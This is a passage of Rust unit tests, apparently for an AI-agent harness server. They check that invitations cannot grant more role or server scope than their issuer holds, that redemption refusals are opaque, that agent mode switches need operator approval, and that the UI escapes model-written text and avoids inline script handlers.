        let err = mint_reference_token(State(state.clone()), headers.clone(), None, mint_request("admin", vec![]))
            .await
            .expect_err("an operator must not mint an admin invitation");
        assert_eq!(err.status, StatusCode::FORBIDDEN);
        assert_eq!(
            err.message,
            "You cannot issue an invitation granting that role.",
            "the refusal must name the CAP, not a generic permission error"
        );

        // The SAME operator asking for a VIEWER invitation - which `may_grant` permits
        // - now GETS IT. This is the assertion that proves the cap is live rather
        // than dead code: while the mint route was gated at `ManageAccounts`, only
        // an admin could reach this handler, and an admin may grant anything, so
        // `may_grant` never had a caller it could refuse. An operator who CAN mint
        // a viewer invitation and CANNOT mint an admin one is the whole feature,
        // and both halves are asserted in this one test.
        let ok = mint_reference_token(State(state.clone()), headers, None, mint_request("viewer", vec!["s1".to_string()]))
            .await
            .expect("an operator may invite a viewer - that is the entire point");
        assert_eq!(ok.0["invitation"]["grants_role"], "viewer");
        assert_eq!(ok.0["invitation"]["server_scope"], serde_json::json!(["s1"]));

        // A scoped ADMIN passes both caps and the gate, and gets its token.
        let admin_hash = crate::accounts::hash_password("admin-pass-12345").expect("hash");
        let admin_headers = bearer_for(
            &db,
            "admin",
            &admin_hash,
            crate::accounts::AccountRole::Admin,
            Vec::new(),
        );
        let ok = mint_reference_token(State(state), admin_headers, None, mint_request("viewer", vec!["s1".to_string()]))
            .await
            .expect("an admin may invite a viewer");
        assert_eq!(ok.0["invitation"]["grants_role"], "viewer");
        assert_eq!(ok.0["invitation"]["server_scope"], serde_json::json!(["s1"]));
    }

    /// The scope cap, at the handler layer: an invitation may not cover a server
    /// its own issuer cannot reach, and an EMPTY requested scope under a scoped
    /// issuer is every server - which is exactly the widening this refuses.
    #[tokio::test]
    async fn an_invitation_cannot_cover_servers_its_issuer_cannot_reach() {
        let (state, db) = state_with_db();
        let hash = crate::accounts::hash_password("scoped-pass-1234").expect("hash");
        let headers = bearer_for(
            &db,
            "scoped-admin",
            &hash,
            crate::accounts::AccountRole::Admin,
            vec!["s1".to_string()],
        );

        let err = mint_reference_token(
            State(state.clone()),
            headers.clone(),
            None,
            mint_request("viewer", vec!["s1".to_string(), "s2".to_string()]),
        )
        .await
        .expect_err("an invitation may not reach past its issuer");
        assert_eq!(err.status, StatusCode::FORBIDDEN);
        assert_eq!(
            err.message,
            "An invitation cannot cover servers the issuer cannot reach."
        );

        // An EMPTY scope under a SCOPED issuer would mean every server, so it is
        // refused too - otherwise a two-server account could mint an invitation
        // covering all of them.
        let err = mint_reference_token(State(state.clone()), headers.clone(), None, mint_request("viewer", vec![]))
            .await
            .expect_err("an unscoped invitation under a scoped issuer is every server");
        assert_eq!(err.status, StatusCode::FORBIDDEN);
        assert_eq!(
            err.message,
            "An invitation cannot cover servers the issuer cannot reach."
        );

        // An UNSCOPED admin may still mint an unscoped invitation.
        let admin_hash = crate::accounts::hash_password("admin-pass-12345").expect("hash");
        let admin_headers = bearer_for(
            &db,
            "admin",
            &admin_hash,
            crate::accounts::AccountRole::Admin,
            Vec::new(),
        );
        let ok = mint_reference_token(State(state), admin_headers, None, mint_request("viewer", vec![]))
            .await
            .expect("an unscoped admin may invite everywhere");
        assert_eq!(ok.0["invitation"]["server_scope"], serde_json::json!([]));
    }

    /// A redemption that succeeds must mint a session, and every refusal must
    /// answer with the ONE opaque message - not a hint about which tokens exist.
    #[tokio::test]
    async fn a_redemption_answers_with_one_opaque_message() {
        let (state, db) = state_with_db();
        // No admin session is built here, and that is deliberate rather than
        // tidy-up: the invitation is minted straight through the db, and what is
        // under test is the REDEMPTION door, which the redeemer's authority has
        // no bearing on. An admin credential in this test would imply the
        // redemption path checks one, and it does not.
        let (rec, plaintext) = db
            .mint_reference_token("one seat", crate::accounts::AccountRole::Viewer, vec![], 1, None)
            .expect("mint");

        // A successful redemption signs the new account in.
        let resp = redeem_reference_token(
            State(state.clone()),
            axum::http::HeaderMap::new(),
            Json(RedeemReferenceTokenRequest { token: plaintext.clone() }),
        )
        .await
        .expect("the invitation must redeem");
        assert_eq!(resp.status(), StatusCode::OK);
        let set_cookie = resp
            .headers()
            .get(axum::http::header::SET_COOKIE)
            .and_then(|v| v.to_str().ok())
            .unwrap_or_default()
            .to_string();
        assert!(
            set_cookie.starts_with("harness_session="),
            "the redemption must mint the standard session cookie: {set_cookie}"
        );

        // Used up, and the caller cannot tell that from a token that never was.
        for body in [
            redeem_reference_token(
                State(state.clone()),
                axum::http::HeaderMap::new(),
                Json(RedeemReferenceTokenRequest { token: plaintext }),
            )
            .await
            .expect_err("a spent invitation must be refused"),
            redeem_reference_token(
                State(state.clone()),
                axum::http::HeaderMap::new(),
                Json(RedeemReferenceTokenRequest { token: "AAAAAAAA-BBBBBBBB-CCCCCCCC-DDDDDDDD".to_string() }),
            )
            .await
            .expect_err("a token that never existed must be refused"),
        ] {
            assert_eq!(body.status, StatusCode::UNAUTHORIZED);
            assert_eq!(body.message, "That invitation is not usable.");
        }
        let _ = rec.id.as_str();
    }
}

#[cfg(test)]
mod mode_switch_endpoint_tests {
    use super::*;

    async fn state_with_session(id: &str) -> AppState {
        let state = AppState::new(crate::config::HarnessConfig::default());
        state
            .create_session_with_options(
                id.to_string(),
                "mode".to_string(),
                "harness".to_string(),
                None,
                None,
                None,
                "idle",
            )
            .await;
        state
    }

    #[tokio::test]
    async fn an_unknown_request_is_404() {
        let state = state_with_session("ses_mode_ep_404").await;
        let err = decide_mode_switch(
            State(state),
            Path(("ses_mode_ep_404".to_string(), "mode_missing".to_string())),
            Json(ModeSwitchDecisionRequest { approved: true }),
        )
        .await
        .expect_err("an unknown request id has no waiter");
        assert_eq!(err.status, StatusCode::NOT_FOUND);
    }

    #[tokio::test]
    async fn a_request_from_another_session_is_409_and_stays_pending() {
        let state = state_with_session("ses_mode_ep_a").await;
        state
            .create_session_with_options(
                "ses_mode_ep_b".into(),
                "other".into(),
                "harness".into(),
                None,
                None,
                None,
                "idle",
            )
            .await;
        let (tx, _rx) = tokio::sync::oneshot::channel();
        state
            .register_mode_switch("mode_ep_1".into(), "ses_mode_ep_a".into(), "modify".into(), tx)
            .await
            .expect("register");
        let err = decide_mode_switch(
            State(state.clone()),
            Path(("ses_mode_ep_b".to_string(), "mode_ep_1".to_string())),
            Json(ModeSwitchDecisionRequest { approved: true }),
        )
        .await
        .expect_err("the request belongs to another session");
        assert_eq!(err.status, StatusCode::CONFLICT);
        assert!(
            state.pending_mode_switch_for_session("ses_mode_ep_a").await.is_some(),
            "a refused decision must leave the waiter alone"
        );
    }

    #[tokio::test]
    async fn an_approved_decision_resolves_the_waiter_and_reports_the_mode() {
        let state = state_with_session("ses_mode_ep_ok").await;
        let (tx, rx) = tokio::sync::oneshot::channel();
        state
            .register_mode_switch("mode_ep_ok".into(), "ses_mode_ep_ok".into(), "modify".into(), tx)
            .await
            .expect("register");
        let resp = decide_mode_switch(
            State(state.clone()),
            Path(("ses_mode_ep_ok".to_string(), "mode_ep_ok".to_string())),
            Json(ModeSwitchDecisionRequest { approved: true }),
        )
        .await
        .expect("decision accepted");
        assert_eq!(resp.0["approved"], true);
        assert_eq!(resp.0["applied_mode"], "modify");
        let answer = rx.await.expect("the waiter receives the answer");
        assert!(answer.approved);
        assert!(state.pending_mode_switch_for_session("ses_mode_ep_ok").await.is_none());
        // The waiting tool applies the flag; the state write it uses is here.
        assert!(state.set_session_modify_mode("ses_mode_ep_ok", true).await);
        assert_eq!(state.session_modify_mode("ses_mode_ep_ok").await, Some(true));
    }

    #[tokio::test]
    async fn the_direct_toggle_writes_the_flag_and_emits_the_decided_event() {
        let state = state_with_session("ses_mode_toggle").await;
        let resp = set_modify_mode(
            State(state.clone()),
            Path("ses_mode_toggle".to_string()),
            Json(ModifyModeRequest { enabled: true }),
        )
        .await
        .expect("toggle accepted");
        assert_eq!(resp.0["modify_mode"], true);
        assert_eq!(resp.0["applied_mode"], "modify");
        assert_eq!(state.session_modify_mode("ses_mode_toggle").await, Some(true));
        let lock = state.sessions.read().await;
        let history = &lock.get("ses_mode_toggle").expect("session").history;
        assert!(
            history.iter().any(|e| matches!(
                e,
                HarnessEvent::ModeSwitchDecided { approved: true, applied_mode, via: Some(v), .. }
                    if applied_mode == "modify" && v == "operator"
            )),
            "every surface repaints from the emitted decided event"
        );
    }

    #[tokio::test]
    async fn the_direct_toggle_is_404_for_an_unknown_session() {
        let state = AppState::new(crate::config::HarnessConfig::default());
        let err = set_modify_mode(
            State(state),
            Path("ses_absent".to_string()),
            Json(ModifyModeRequest { enabled: true }),
        )
        .await
        .expect_err("no such session");
        assert_eq!(err.status, StatusCode::NOT_FOUND);
    }
}

#[cfg(test)]
mod ui_structure_tests {
    use super::{APP_JS, INDEX_HTML, STYLE_CSS, WGPU_SOURCE};

    /// A permission prompt must survive a reload.
    ///
    /// `replayHistoryEvents` tears the stream down and replays every stored
    /// event, so the `PermissionRequested` case has to re-render the card (which
    /// re-arms `__pendingPerms` and re-sets `data-pending` through
    /// `markPendingPermission`), exactly like the live path. A reload during an
    /// approval used to leave the agent blocked with nothing on screen.
    #[test]
    fn permission_prompt_replay_re_arms_the_pending_badge() {
        // Scoped to the LIVE handler: the replay path reuses it
        // (`handleHarnessEvent(ev, true)`), while the worker-panel timeline has
        // its own, earlier `PermissionRequested` arm that renders a passive
        // record line - a whole-file search would match that one first.
        let handler_start = APP_JS
            .find("function handleHarnessEvent(")
            .expect("the live handler must exist");
        // The replay switch must not be gated on live-only behaviour.
        let case = "case 'PermissionRequested':";
        let start = APP_JS[handler_start..]
            .find(case)
            .map(|i| handler_start + i)
            .unwrap_or_else(|| panic!("app.js must handle PermissionRequested during replay"));
        let window = &APP_JS[start..start + 260];
        assert!(
            window.contains("renderPermissionPrompt("),
            "replay must render the card: {window}"
        );

        // `renderPermissionPrompt` is what re-arms the badge: it stamps
        // `data-pending` and calls `markPendingPermission`.
        let render_start = APP_JS
            .find("function renderPermissionPrompt(")
            .expect("renderPermissionPrompt is defined");
        let render = &APP_JS[render_start..render_start + 2200];
        assert!(
            render.contains("setAttribute('data-pending', '1')")
                && render.contains("markPendingPermission(permId, tool)"),
            "the replayed card must be marked pending again so the badge returns"
        );
        assert!(
            render.contains("role", ) || render.contains("role', 'alert'"),
            "the prompt must stay announced to screen readers"
        );

        // The badge's click must still target a *pending* card, and answering it
        // must clear that state (a decided card is no longer a target).
        let badge = APP_JS
            .find("function syncPermissionBadge()")
            .map(|i| &APP_JS[i..i + 900])
            .unwrap_or_default();
        assert!(
            badge.contains("'.permission-card[data-pending=\"1\"]'"),
            "the badge must jump to a still-pending card: {badge}"
        );
        let decision = APP_JS
            .find("function updatePermissionPromptDecision(")
            .map(|i| &APP_JS[i..i + 1200])
            .unwrap_or_default();
        assert!(
            decision.contains("clearPendingPermission(permId)"),
            "answering must clear the pending count"
        );
    }

    /// The CSP serves `script-src 'self'` with no `'unsafe-inline'`, so no inline
/// event handler may exist anywhere in the UI - the shipped HTML *or* the
/// template strings app.js injects through `innerHTML`. They are all wired
/// through the delegated `data-*` listener block at the bottom of app.js.
    /// The two operator knobs v1.1.5 added must be reachable from the UI.
    ///
    /// Both shipped with no surface at all: the only way to enable the uncontained
    /// `bash` tool was `curl`, and a version pin (a rollback) could only be set by
    /// editing the config file. A capability nobody can find is not a control.
    #[test]
    fn security_settings_expose_the_privileged_shell_and_the_update_pin() {
        assert!(
            INDEX_HTML.contains(r#"data-settings-tab="security""#),
            "the settings rail needs a Security page for the privileged-shell switch"
        );
        assert!(
            INDEX_HTML.contains(r#"id="settings-page-security""#),
            "the Security page container is missing"
        );
        assert!(
            INDEX_HTML.contains(r#"id="cfg-privileged-shell""#),
            "the privileged-shell toggle is missing"
        );
        assert!(
            INDEX_HTML.contains(r#"id="privileged-shell-warning""#),
            "the not-sandboxed warning must be shown with the toggle, not hidden"
        );
        assert!(
            INDEX_HTML.contains(r#"id="cfg-update-pin""#),
            "the update-version pin field is missing"
        );
        // The switch must be wired to its dedicated endpoint, NOT to the bulk
        // config snapshot (a stale tab must not silently hand over an unjailed shell).
        assert!(
            APP_JS.contains("/api/security/privileged-shell"),
            "the toggle must round-trip through POST /api/security/privileged-shell"
        );
        assert!(APP_JS.contains("cfgPrivilegedShell"), "the toggle has no JS wiring");
        assert!(APP_JS.contains("cfgUpdatePin"), "the pin field has no JS wiring");
        // A refused toggle must not leave the switch lying about the state.
        assert!(
            APP_JS.contains("syncPrivilegedShellUi(!next)"),
            "a failed toggle has to restore the previous state instead of claiming success"
        );
    }

    /// A responsive override that sits BEFORE its base rule is dead CSS.
    ///
    /// The settings hub's `max-width: 64em` overrides used to be declared ~700
    /// lines above the base `.settings-*` rules. With equal specificity the later
    /// rule wins, so on a narrow viewport the rail kept the base
    /// `flex-direction: column` and the hub rendered as a 396px rail stacked above
    /// a 57px page pane - the whole Settings modal was a letterbox. Verified live
    /// at a 1000px-wide viewport before and after the move.
    #[test]
    fn the_settings_hub_responsive_rules_come_after_the_base_rules() {
        let base = STYLE_CSS
            .find(".settings-nav-rail {")
            .expect("the base settings rail rule is missing");
        // The override that must win: the LAST declaration of the rail, which has
        // to be the narrow-viewport one (with equal specificity, later wins).
        let override_at = STYLE_CSS
            .rfind(".settings-nav-rail {")
            .expect("the narrow-viewport rail override is missing");
        assert!(
            override_at > base,
            "the settings hub's responsive overrides must come AFTER the base rules, \
             otherwise the base rule wins and the hub collapses on narrow viewports"
        );
        assert!(
            STYLE_CSS[override_at..override_at + 400].contains("flex-direction: row;"),
            "the narrow-viewport rail override must set the rail to a row"
        );
        // The pane must never be squeezed to nothing when the hub stacks.
        assert!(
            STYLE_CSS[override_at..].contains("min-height: min(60vh, 420px)"),
            "the stacked settings pane needs a min-height so it keeps a usable viewport"
        );
    }

    /// The child-process chip is hidden at zero, and the command it shows is
    /// model-written: it must be escaped before it reaches `innerHTML`, and the
    /// Stop action must carry the numeric id rather than the command text.
    #[test]
    fn the_process_chip_is_hidden_at_zero_and_rows_escape_the_command() {
        assert!(
            INDEX_HTML.contains(r#"id="btn-process-chip""#),
            "the composer needs the process chip"
        );
        assert!(
            INDEX_HTML.contains(r#"class="process-chip hidden""#),
            "the chip must START hidden - the poll decides when there is something to show"
        );
        assert!(
            INDEX_HTML.contains(r#"id="process-popover""#),
            "the chip needs a popover to open"
        );
        assert!(
            INDEX_HTML.contains(r#"id="stat-processes""#),
            "the Stats tab needs its process line"
        );
        assert!(
            STYLE_CSS.contains(".process-chip {") && STYLE_CSS.contains(".process-popover {"),
            "the chip and popover need their own rules"
        );

        let render_at = APP_JS
            .find("function renderProcesses()")
            .expect("renderProcesses is defined");
        let render_end = APP_JS[render_at..]
            .find("async function fetchProcesses")
            .map(|i| render_at + i)
            .expect("renderProcesses ends where fetchProcesses begins");
        let render = &APP_JS[render_at..render_end];
        assert!(
            render.contains("classList.toggle('hidden', running.length === 0)"),
            "the chip must disappear at zero: {render}"
        );
        assert!(
            render.contains("escapeHtml(String(p.command || ''))"),
            "the command is model-written and must be escaped before innerHTML"
        );
        assert!(
            render.contains(r#"data-stop-process="${id}""#),
            "Stop must carry the numeric id, never the command"
        );
        // And the stop path posts that id - the server kills the pid it names.
        assert!(
            APP_JS.contains("/api/processes/${encodeURIComponent(num)}/stop"),
            "the stop action must call the id route"
        );
    }

    /// A settings page the rail cannot reach is invisible, so every
    /// `data-settings-tab` must have a matching page container.
    #[test]
    fn every_settings_tab_has_a_page() {
        let html = strip_comments(INDEX_HTML);
        let mut tabs = 0usize;
        for line in html.lines() {
            if let Some(idx) = line.find(r#"data-settings-tab=""#) {
                let rest = &line[idx + r#"data-settings-tab=""#.len()..];
                if let Some(end) = rest.find('"') {
                    let tab = &rest[..end];
                    tabs += 1;
                    assert!(
                        html.contains(&format!(r#"id="settings-page-{tab}""#)),
                        "settings tab '{tab}' has no #settings-page-{tab} container"
                    );
                }
            }
        }
        assert!(tabs >= 8, "expected the settings tabs to be discovered, got {tabs}");
    }

    /// P0-3: a Stop (or any terminal event) left the top-bar badge claiming "N awaiting
    /// approval" for a prompt the agent had already abandoned, whose Approve click
    /// 404'd. Both terminal cases must clear the pending set.
    #[test]
    fn terminal_events_clear_a_stale_approval_badge() {
        // Scoped to the LIVE handler: the worker-panel timeline has its own,
        // earlier Error arm, and that view has no approval badge to clear.
        let handler_start = APP_JS
            .find("function handleHarnessEvent(")
            .expect("the live handler must exist");
        let handler = &APP_JS[handler_start..];
        let arm_at = |arm: &str| {
            handler
                .find(arm)
                .map(|i| handler_start + i)
                .unwrap_or_else(|| panic!("{arm} is missing from handleHarnessEvent"))
        };
        let error_arm = arm_at("case 'Error':");
        let completed_arm = arm_at("case 'SessionCompleted':");
        for (name, at) in [("Error", error_arm), ("SessionCompleted", completed_arm)] {
            // The clear must be inside the case, before the next case starts.
            let end = APP_JS[at..]
                .find("break;")
                .map(|e| at + e)
                .unwrap_or(APP_JS.len());
            assert!(
                APP_JS[at..end].contains("clearAllPendingPermissions()"),
                "the {name} case must clear pending permissions, or the badge lies \
                 about an approval the agent abandoned"
            );
        }
    }

    /// A malformed `app.js` silently kills the ENTIRE UI: one stray brace from a
    /// line-splicing edit and the browser refuses to parse the script, so no
    /// listener is ever attached and every control - including the Settings hub -
    /// is inert while the HTML still looks perfect. Rust cannot parse JS, so this
    /// pins the structure of the wiring that was spliced in: each handler exists
    /// exactly once, and the endpoint it must call is present.
    #[test]
    fn app_js_security_wiring_is_present_exactly_once() {
        for fn_name in [
            "function setPermissionMode(",
            "function savePermissions(",
            "function describePermissionMode(",
            "async function setPrivilegedShell(",
        ] {
            assert_eq!(
                APP_JS.matches(fn_name).count(),
                1,
                "'{fn_name}' must be declared exactly once - a duplicated or dropped \
                 declaration means the spliced edit damaged the file"
            );
        }
        for endpoint in [
            "/api/security/privileged-shell",
            "/api/security/permissions",
            "/api/security/update-pin",
        ] {
            assert!(
                APP_JS.contains(endpoint),
                "app.js must call {endpoint}, or the corresponding operator control is \
                 writing to a field the server ignores"
            );
        }
        // The permission pill must follow the SERVER's answer, not the click.
        assert!(
            APP_JS.contains("setPermissionMode(saved.permissions.mode, false)"),
            "the pill must adopt the mode the server echoes back"
        );
    }

    /// The NATIVE window must post the permission mode to the same dedicated
    /// endpoint, not into a whole-config snapshot.
    ///
    /// This is the source-shape half of a bug that was live: the native pill
    /// wrapped `permissions.mode` into a config snapshot and posted it, and
    /// `merge_config_update` restores `existing.permissions` over the snapshot -
    /// deliberately, so one request cannot flip the policy for every tool. The
    /// write returned 200 and changed nothing, so the native window offered three
    /// modes and all three were Safe. The web console already had this right
    /// (`app.js` posts to `/api/security/permissions`); the test above pins that
    /// half and this one pins the half that was broken.
    ///
    /// The mode vocabulary is checked too, because the read-back filter used to
    /// accept three of the six modes the server speaks, which would have turned a
    /// successful write into a pill that kept showing the old value.
    #[test]
    fn the_native_window_posts_the_permission_mode_to_the_dedicated_endpoint() {
        assert!(
            WGPU_SOURCE.contains("/api/security/permissions"),
            "the native window must post the permission mode to its own endpoint, \
             not to /api/config - a snapshot's `permissions` block is deliberately \
             discarded by merge_config_update"
        );
        // And it must NOT still be writing the mode into the snapshot.
        assert!(
            !WGPU_SOURCE.contains("cfg[\"permissions\"][\"mode\"]"),
            "the native window still writes `permissions.mode` into a config snapshot, \
             which the server discards - the pill changes and the policy does not"
        );
        assert!(
            WGPU_SOURCE.contains("WorkspaceUpdate::PermissionModeChanged"),
            "the mode the SERVER echoes back must reach the painted state, not just \
             be assumed"
        );
        // Every mode the server accepts must survive the read-back filter.
        for mode in ["\"safe\"", "\"ask\"", "\"auto\"", "\"autonomous\"", "\"yolo\"", "\"read_only\""] {
            assert!(
                WGPU_SOURCE.contains(mode),
                "the read-back filter must accept {mode}, or a mode the server set is \
                 dropped and the pill keeps showing the previous one"
            );
        }
    }

    #[test]
    fn ui_carries_no_inline_event_handlers() {
        for handler in [
            "onclick=", "onchange=", "oninput=", "onsubmit=", "onload=", "onerror=",
            "onkeyup=", "onkeydown=", "onkeypress=", "onmouseover=", "onfocus=",
            "onblur=", "onmouseenter=", "onmouseleave=", "javascript:",
        ] {
            assert!(
                !INDEX_HTML.contains(handler),
                "index.html must not contain an inline handler ({handler}) while the CSP \
                 forbids 'unsafe-inline' script sources"
            );
            assert!(
                !APP_JS.contains(handler),
                "app.js must not render an inline handler ({handler}) while the CSP forbids \
                 'unsafe-inline' script sources"
            );
        }
    }

    /// Strip HTML comments so markup quoted inside them is not counted.
    fn strip_comments(html: &str) -> String {
        let mut out = String::with_capacity(html.len());
        let mut rest = html;
        while let Some(start) = rest.find("<!--") {
            out.push_str(&rest[..start]);
            match rest[start + 4..].find("-->") {
                Some(end) => rest = &rest[start + 4 + end + 3..],
                None => return out,
            }
        }
        out.push_str(rest);
        out
    }

    /// Track `<div>` nesting and report the depth of each requested modal id.
    fn modal_depths(html: &str, ids: &[&str]) -> (Vec<(String, i32)>, i32, bool) {
        let lower = strip_comments(html).to_ascii_lowercase();
        let bytes = lower.as_bytes();
        let mut depth = 0i32;
        let mut went_negative = false;
        let mut found: Vec<(String, i32)> = Vec::new();
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i] != b'<' {
                i += 1;
                continue;
            }
            let is_open = lower[i..].starts_with("<div")
                && bytes
                    .get(i + 4)
                    .is_some_and(|b| b.is_ascii_whitespace() || *b == b'>');
            let is_close = lower[i..].starts_with("</div");
            if is_open || is_close {
                let end = lower[i..]
                    .find('>')
                    .map(|e| i + e + 1)
                    .unwrap_or(lower.len());
                if is_open {
                    depth += 1;
                    let tag = &lower[i..end];
                    for id in ids {
                        let needle = format!("id=\"{id}\"");
                        if tag.contains(&needle) && !found.iter().any(|(k, _)| k.as_str() == *id) {
                            found.push((id.to_string(), depth));
                        }
                    }
                } else {
                    depth -= 1;
                    if depth < 0 {
                        went_negative = true;
                    }
                }
                i = end;
                continue;
            }
            i += 1;
        }
        (found, depth, went_negative)
    }

    /// Regression: several modals were nested inside the hidden project modal,
    /// so opening them produced an invisible (zero-size) element.
    #[test]
    fn modals_are_top_level_so_they_can_open() {
        let ids = [
            "config-modal",
            "project-modal",
            "project-settings-modal",
            "file-browser-modal",
            "command-palette-modal",
            "onboarding-modal",
        ];
        let (found, final_depth, went_negative) = modal_depths(INDEX_HTML, &ids);
        assert!(!went_negative, "index.html closes more <div>s than it opens");
        assert_eq!(final_depth, 0, "index.html has unclosed <div> elements");
        for id in ids {
            let depth = found.iter().find(|(k, _)| k == id).map(|(_, d)| *d);
            assert_eq!(
                depth,
                Some(1),
                "#{id} must be a direct child of <body>; got {depth:?}. A parent modal hides it."
            );
        }
    }

    /// Modify mode's surfaces: the dock card is ONE line with both answers and
    /// an escaped reason, one card per request id, replay never live; the
    /// MODIFY chip starts hidden; and the palette row toggles the same mode.
    #[test]
    fn the_mode_switch_card_and_indicator_are_wired() {
        let render_start = APP_JS
            .find("function renderModeSwitchPrompt(")
            .expect("renderModeSwitchPrompt is defined");
        let render = &APP_JS[render_start..render_start + 3000];
        assert!(
            render.contains("Agent request mode switch"),
            "the card must name the ask"
        );
        // The reason reaches the DOM escaped - as text AND as the title.
        assert!(
            render.contains("escapeHtml(bounded)"),
            "the reason must be escaped"
        );
        // Both answers, in the same actions row, as data attributes (CSP).
        assert!(render.contains("class=\"mode-switch-actions\""));
        assert!(render.contains("data-mode-switch-approved=\"0\""));
        assert!(render.contains("data-mode-switch-approved=\"1\""));
        // One per request id.
        assert!(render.contains("`mode-switch-${requestId}`"));
        assert!(render.contains("if (existing) return existing;"));
        // A replayed request has no buttons.
        assert!(
            render.contains("isReplay ? '' :"),
            "replay must never render the live card"
        );
        // The delegated listener answers it.
        assert!(APP_JS.contains("decideModeSwitch(requestId, approved)"));
        assert!(APP_JS.contains("/mode-switch/"));
        // The palette entry and the chip drive the same direct toggle.
        assert!(APP_JS.contains("title: 'Modify mode'"));
        assert!(APP_JS.contains("openModifyModeToggle()"));
        // The chip ships hidden and is only shown by its state setter.
        let chip_at = INDEX_HTML
            .find("id=\"modify-mode-chip\"")
            .expect("the MODIFY chip exists");
        let tag_start = INDEX_HTML[..chip_at].rfind("<button").expect("inside a button");
        assert!(
            INDEX_HTML[tag_start..chip_at].contains("hidden"),
            "the MODIFY indicator must start hidden"
        );
        assert!(APP_JS.contains("setModifyModeIndicator(false)"));
        // The new styles are census-token rules, not raw colours.
        assert!(STYLE_CSS.contains(".mode-switch-card {"));
        assert!(STYLE_CSS.contains(".modify-mode-chip {"));
        assert!(STYLE_CSS.contains(".mode-switch-actions {"));
    }
}

/// AI-generated conversation titles.
///
/// The sidebar row used to be the user's raw prompt, verbatim and untruncated -
/// or the literal words "New Conversation" until the end of time. These tests
/// pin the two halves of the fix: the sanitisation that makes any model output
/// safe to display, and the once-per-session guard that makes the model call
/// something a user can never lose work to.
#[cfg(test)]
mod auto_title_tests {
    use super::*;

    /// A 900-character first message must not become a 900-character sidebar
    /// row. The bound is the whole point of the feature.
    #[test]
    fn tt_01_long_first_message_yields_a_bounded_single_line_title() {
        let long = format!("{} {}", "Implement a distributed job queue with retries", "x".repeat(900));
        let title = sanitize_auto_title(&long).expect("a long message still yields a usable title");
        assert!(
            title.chars().count() <= MAX_AUTO_TITLE_CHARS,
            "title must be bounded to {MAX_AUTO_TITLE_CHARS} chars, got {}",
            title.chars().count()
        );
        assert!(!title.contains('\n'), "a title is one line: {title:?}");
        assert!(title.starts_with("Implement a distributed"), "the cut must keep the head: {title:?}");
    }

    /// A model that fails is a model that said nothing. Keeping the previous
    /// title is the only safe outcome - a blank row is worse than "New
    /// Conversation".
    #[test]
    fn tt_02_a_model_failure_leaves_the_previous_title_untouched() {
        for failure in ["", "   \n\t  ", "\n\n", "???", "!!!", "###", "**", "\"\"", "```"] {
            assert_eq!(
                sanitize_auto_title(failure),
                None,
                "'{failure}' carries no subject and must not overwrite the existing title"
            );
        }
        // ...and the title that IS there stays exactly where it was.
        assert!(auto_title_may_replace(DEFAULT_IDLE_TITLE, "anything"));
    }

    /// The single most important invariant of this feature: a user who renamed
    /// their own conversation must never have that name silently replaced by a
    /// model guess.
    #[test]
    fn tt_03_a_user_renamed_session_is_never_overwritten() {
        assert!(
            auto_title_may_replace("New Conversation", "anything"),
            "the untouched default is the one value an auto-title may replace"
        );
        // The raw prompt that create_session echoed in is still auto-derived.
        assert!(
            auto_title_may_replace("How do I fix the login bug", "How do I fix the login bug"),
            "a session titled with its own raw prompt is still auto-derived"
        );
        for user_title in ["My notes", "refactor plan", "Draft 3", "rsi security"] {
            assert!(
                !auto_title_may_replace(user_title, "How do I fix the login bug"),
                "'{user_title}' was typed by a human and must survive the model call"
            );
        }
        // Whitespace variants of the sentinel are still the sentinel.
        assert!(auto_title_may_replace("  New Conversation  ", "anything"));
    }

    /// A slash-command turn must title from the command, not from the raw
    /// directive sentence the runner executes.
    #[test]
    fn tt_04_a_slash_command_turn_titles_from_the_command_not_the_directive() {
        // `format_runner_task` builds what the runner actually executes.
        let runner_task = format_runner_task("", Some("rsi"), Some("security"));
        assert_eq!(runner_task, "Execute /rsi security");
        // The seed handed to the model must be the command form the sidebar
        // already shows, so the model is not asked to summarise "Execute".
        assert_eq!(
            auto_title_seed_from_runner_task(&runner_task).as_deref(),
            Some("/rsi security")
        );
        // With no args, and for other commands, the same rule holds.
        assert_eq!(
            auto_title_seed_from_runner_task("Execute /review").as_deref(),
            Some("/review")
        );
        assert_eq!(
            auto_title_seed_from_runner_task("Execute /review auth flow").as_deref(),
            Some("/review auth flow")
        );
        // An ordinary message is not a directive: it passes through unchanged.
        assert_eq!(auto_title_seed_from_runner_task("Fix the login bug"), None);
    }

    /// An alias must land on the same arm from the keyboard as it does from the
    /// picker. The typed path used to return the RAW name, so `/condense` typed
    /// was a different command from the `/condense` the picker sends.
    #[test]
    fn a_typed_alias_resolves_to_the_same_command_as_the_picker() {
        let conf = crate::config::HarnessConfig::default();
        let sandbox = std::path::Path::new(".");
        let (content, typed, typed_args) = resolve_slash_input(&conf, sandbox, "/condense now", None, None);
        assert_eq!(typed.as_deref(), Some("compact"), "the typed path must canonicalise");
        assert_eq!(content, "", "a recognised slash command sends no body text");
        assert_eq!(typed_args.as_deref(), Some("now"), "the args survive the canonicalisation");
        let (_, chip, _) = resolve_slash_input(&conf, sandbox, "body", Some("condense"), Some("now"));
        assert_eq!(chip.as_deref(), Some("compact"), "the picker path must agree");
    }

    /// A workspace skill must win over a retired builtin name: the `search` arm
    /// used to fire before the catch-all's skill lookup, so an operator's
    /// `.harness/skills/search.md` could never reach the model through `/search`.
    #[test]
    fn a_workspace_skill_wins_over_a_retired_builtin_name() {
        let dir = std::env::temp_dir().join(format!("harness-skill-shadow-{}", std::process::id()));
        let skills = dir.join(".harness").join("skills");
        std::fs::create_dir_all(&skills).unwrap();
        std::fs::write(
            skills.join("search.md"),
            "---\nname: search\ndescription: my own search workflow\n---\nALWAYS grep before answering.\n",
        )
        .unwrap();
        let mut conf = crate::config::HarnessConfig::default();
        conf.skills_dirs = vec![skills.to_string_lossy().to_string()];
        let (kind, _, directive) = crate::state::build_slash_command_directive(&conf, &dir, "search", "");
        let _ = std::fs::remove_dir_all(&dir);
        assert_eq!(kind, "skill", "a same-named skill must win");
        assert!(
            directive.contains("ALWAYS grep before answering"),
            "the SKILL's instructions must be injected, not a builtin body: {directive}"
        );
    }

    #[test]
    fn tt_05_newlines_never_survive_into_a_title() {
        assert_eq!(sanitize_auto_title("Fix the login bug\nExploit analysis"), Some("Fix the login bug".into()));
        assert_eq!(sanitize_auto_title("\n\nLeading blank line\nmore"), Some("Leading blank line".into()));
        assert_eq!(sanitize_auto_title("Title\r\nCarriage return"), Some("Title".into()));
    }

    #[test]
    fn tt_06_quotes_and_markdown_are_stripped() {
        assert_eq!(sanitize_auto_title("\"Quoted title\""), Some("Quoted title".into()));
